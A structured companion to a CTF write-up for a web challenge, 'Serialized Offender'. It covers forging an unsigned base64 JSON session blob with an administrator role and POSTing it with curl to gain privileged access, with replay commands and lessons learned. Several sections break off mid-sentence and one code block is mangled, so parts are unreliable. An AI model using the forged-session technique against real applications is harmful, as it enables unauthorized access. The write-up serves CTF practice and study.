# Serialized Offender — Web Exploitation (day-20 challenge, played on event day 26 / 2026-10-26)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-72474251BE4C66C8`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-26/web-day-20-serialized-offender.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-26/web-day-20-serialized-offender.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

The web-exploitation lane ships its challenges on their own calendar: this one carries the id web-exploitation-day-20-serialized-offender but was released and played on the morning of 2026-10-26 (the Layer-1 log rows are stamped event_day: 26). It is a live-target challenge: there is no downloadable artifact. Each attempt's start response hands back one or more target URLs in targets[], and the "answer" is a proof_ string the target prints only after you have actually exploited it. Prompt: Your session is just a blob of misplaced trust. Reshape the bytes, sign nothing, and see what the app suddenly believes about you. All three modes ended CORRECT. The base lagged first blood by ~8 minutes; that gap is the subject of sections 5 and 7. (First-blood times other than the base are not recorded in docs/retro/day-26/analysis-and-plan.md, which tracks the base/day race.) A note on the two "webh

## Concept

The app keeps the caller's identity in a client-held, unsigned, serialized session blob. The server deserializes whatever you send and *trusts the role inside it* — there is no signature, MAC, or server-side session to check it against. "Reshape the bytes, sign nothing" is literal: decode the blob, raise your role, re-encode, send it back, and the app now believes you are privileged. This is a broken-access-control / insecure-deserialization-of-trust bug, not a memory-safety or gadget-chain one — nothing on the client side ever deserializes or executes target bytes.

## Objective

Reproduce the documented solution for Serialized Offender — Web Exploitation (day-20 challenge, played on event day 26 / 2026-10-26) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. The task
- 3. The solve path by hand
- 3. The solve path by hand (command 2)
- 3. The solve path by hand (command 3)

## Tools

curl, python, strings, file, git

## Phases

### analysis: 1. The task

Delivered: nothing to download. The base start (start.json) returns one target: Questions and format. Every mode asks the same single kind of question, once per target: id proof-N, "Recover the proof from Target N", answer_format.kind = exact_text ("Submit the exact proof recovered from this target."), normalization: trim. The base and the Time Trial have one question (proof-1). The Mastery (mastery/start.json) has four — proof-1…proof-4, each tagged set: 1…4 and each pointing at its own target

**Expected:** Target 1: https://44e273…2026.huntress.ctf.games/

### exploitation: 3. The solve path by hand

Everything below is GET for recon and one crafted POST for the payoff. Use the toolkit's scoped client or curl; the requests are tiny. Step 1 — read the app's own clue endpoint. The landing page links a small JSON "clues" route. On our base variant: Three things matter: feature_route is the path that consumes the session (/process-e04a42 on this variant — it is randomized per instance, see §5), and current_role tells you the role you start as (analyst). Step 2 — learn the request shape. A compan

Documented artifact:
GET /api/state-format
→ POST , body {"state": ""},
  sample inner object {"user":"analyst","role":"analyst"}

**Expected:** GET /api/clues
{"framework":"Quarkus","feature_route":"/process-e04a42","current_role":"analyst", ...}

### exploitation: 3. The solve path by hand (command 2)

Everything below is GET for recon and one crafted POST for the payoff. Use the toolkit's scoped client or curl; the requests are tiny. Step 1 — read the app's own clue endpoint. The landing page links a small JSON "clues" route. On our base variant: Three things matter: feature_route is the path that consumes the session (/process-e04a42 on this variant — it is randomized per instance, see §5), and current_role tells you the role you start as (analyst). Step 2 — learn the request shape. A compan

```bash
python3 -c 'import base64,json; \
  b=base64.urlsafe_b64encode(json.dumps({"user":"analyst","role":"administrator"},separators=(",",":")).encode()).rstrip(b"="); \
  print(b.decode())'
# -> eyJ1c2VyIjoiYW5hbHlzdCIsInJvbGUiOiJhZG1pbmlzdHJhdG9yIn0
```

**Expected:** GET /api/clues
{"framework":"Quarkus","feature_route":"/process-e04a42","current_role":"analyst", ...}

### exploitation: 3. The solve path by hand (command 3)

Everything below is GET for recon and one crafted POST for the payoff. Use the toolkit's scoped client or curl; the requests are tiny. Step 1 — read the app's own clue endpoint. The landing page links a small JSON "clues" route. On our base variant: Three things matter: feature_route is the path that consumes the session (/process-e04a42 on this variant — it is randomized per instance, see §5), and current_role tells you the role you start as (analyst). Step 2 — learn the request shape. A compan

```bash
curl -sS -X POST 'https://44e273….2026.huntress.ctf.games/process-e04a42' \
  -H 'Content-Type: application/json' \
  -d '{"state":"eyJ1c2VyIjoiYW5hbHlzdCIsInJvbGUiOiJhZG1pbmlzdHJhdG9yIn0"}'
```

**Expected:** GET /api/clues
{"framework":"Quarkus","feature_route":"/process-e04a42","current_role":"analyst", ...}

### analysis: 8. Reproduce offline

The live targets are gone, so there is nothing to POST to; what you can reproduce from the saved attempt is the request-craft and the decode of the exact bytes we sent and received. Work on a copy — never run a tool in place on a saved attempt. Against a live instance of this challenge the whole solve is one command (it reads this variant's feature_route from /api/clues and POSTs the elevated blob): All commands use ~/huntress-ctf/.venv/bin/python. No Game Master request is made by any step abov

```bash
cd ~/huntress-ctf
BASE=challenges/day-20/web-exploitation-day-20-serialized-offender

# 1. copy the attempt out so nothing in the repo is rewritten
cp -R "$BASE" /tmp/so-replay
cd /tmp/so-replay

# 2. decode every request/response in the saved exploit log (admit/deny table of §6)
~/huntress-ctf/.venv/bin/python -I - "}
    inner = json.loads(b64(body['state']))          # {"user":..,"role":..}
    resp = b64(e['body']).decode('utf-8', 'replace') # response JSON (b64 in the log)
    import re
    resp = re.sub(r'proof_[0-9a-f]{32}', 'proof_', resp)
    print(e['status'], inner, '->', resp)
PY

# 3. confirm the craft: our elevated blob re-encodes to exactly what we sent
~/huntress-ctf/.venv/bin/python -I -c \
'import base64,json; \
print(base64.urlsafe_b64encode(json.dumps({"user":"analyst","role":"administrator"},separators=(",",":")).encode()).rstrip(b"=").decode())'
# -> eyJ1c2VyIjoiYW5hbHlzdCIsInJvbGUiOiJhZG1pbmlzdHJhdG9yIn0
```

### analysis: 8. Reproduce offline (command 2)

The live targets are gone, so there is nothing to POST to; what you can reproduce from the saved attempt is the request-craft and the decode of the exact bytes we sent and received. Work on a copy — never run a tool in place on a saved attempt. Against a live instance of this challenge the whole solve is one command (it reads this variant's feature_route from /api/clues and POSTs the elevated blob): All commands use ~/huntress-ctf/.venv/bin/python. No Game Master request is made by any step abov

```bash
~/huntress-ctf/.venv/bin/python \
  ~/huntress-ctf/solvers/web/d26_serialized_offender.py  solve
# prints "PROOF proof_"; bank it with tools/verify.py (the base's only submission path)
```

## Lessons Learned

- The auto-hunter has no forge-a-session POST wave, and that is by design. proof_hunt.py has no
- The "sign nothing / trust the webhook" theme is a trap worth naming. The sibling day-19
- Clue display names are not always wire names (the day-19 failure: event_type/owner_scope
- Sweep the privilege word, don't assume admin. The obvious guess (admin) is a 403 here; the
- What to check first next time (this class): GET /api/clues → feature_route +

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-26/web-day-20-serialized-offender.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-26/web-day-20-serialized-offender.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
